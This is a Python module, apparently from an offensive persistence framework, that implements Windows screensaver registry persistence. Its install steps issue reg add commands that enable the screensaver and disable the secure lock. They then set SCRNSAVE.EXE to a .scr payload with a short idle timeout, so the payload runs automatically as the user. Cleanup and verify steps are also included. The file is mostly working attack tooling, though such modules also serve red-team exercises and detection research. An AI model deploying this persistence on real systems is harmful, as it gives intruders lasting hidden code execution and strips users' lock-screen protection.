"""Windows screensaver registry persistence."""

from __future__ import annotations

from typing import Dict, List

from ..base import SairentoTechnique, name_param, no_quotes_newlines, payload_param
from ...core.models import Param, ShellStep, Step

DESKTOP_KEY = r"HKCU\Control Panel\Desktop"


class ScreenSaverTechnique(SairentoTechnique):
    id = "win-screensaver"
    name = "ScreenSaver Registry (HKCU)"
    platform = "windows"
    privilege = "user"
    difficulty = 1
    summary = (
        "Points the user's screensaver (SCRNSAVE.EXE) at a .scr payload and enables the "
        "screensaver so Windows executes it when the idle timeout expires."
    )
    params = [
        name_param(),
        payload_param(r"C:\Tools\payload.scr"),
        Param(
            "timeout",
            "Idle timeout (seconds)",
            default="10",
            help="ScreenSaveTimeOut value in seconds (1-86400)",
        ),
    ]

    def extra_validate(self, params: Dict[str, str], action: str) -> List[str]:
        errors: List[str] = []
        if action == "install" or params.get("timeout") is not None:
            raw = (params.get("timeout") or "").strip()
            if raw:
                try:
                    value = int(raw)
                    if value < 1 or value > 86400:
                        errors.append("parameter 'timeout' must be between 1 and 86400 seconds")
                except ValueError:
                    errors.append("parameter 'timeout' must be an integer number of seconds")
        errors.extend(no_quotes_newlines(params, ["payload"]))
        return errors

    def install_steps(self, ctx, params) -> List[Step]:
        payload = params["payload"]
        timeout = (params.get("timeout") or "10").strip()
        return [
            ShellStep(
                f'reg add "{DESKTOP_KEY}" /v "ScreenSaveActive" /t REG_SZ /d "1" /f',
                "Enable screensaver",
            ),
            ShellStep(
                f'reg add "{DESKTOP_KEY}" /v "ScreenSaveIsSecure" /t REG_SZ /d "0" /f',
                "Disable secure screen lock",
            ),
            ShellStep(
                f'reg add "{DESKTOP_KEY}" /v "SCRNSAVE.EXE" /t REG_SZ /d "{payload}" /f',
                "Set screensaver payload",
            ),
            ShellStep(
                f'reg add "{DESKTOP_KEY}" /v "ScreenSaveTimeOut" /t REG_SZ /d "{timeout}" /f',
                "Set screensaver idle timeout",
            ),
        ]

    def remove_steps(self, ctx, params) -> List[Step]:
        steps: List[Step] = []
        for value in ("ScreenSaveActive", "ScreenSaveIsSecure", "SCRNSAVE.EXE", "ScreenSaveTimeOut"):
            steps.append(
                ShellStep(
                    f'reg delete "{DESKTOP_KEY}" /v "{value}" /f >nul 2>&1',
                    f"Delete screensaver value {value}",
                    ignore_error=True,
                )
            )
        return steps

    def verify_steps(self, ctx, params) -> List[Step]:
        return [
            ShellStep(
                f'reg query "{DESKTOP_KEY}" /v "SCRNSAVE.EXE" >nul 2>&1',
                "Query SCRNSAVE.EXE value",
            )
        ]
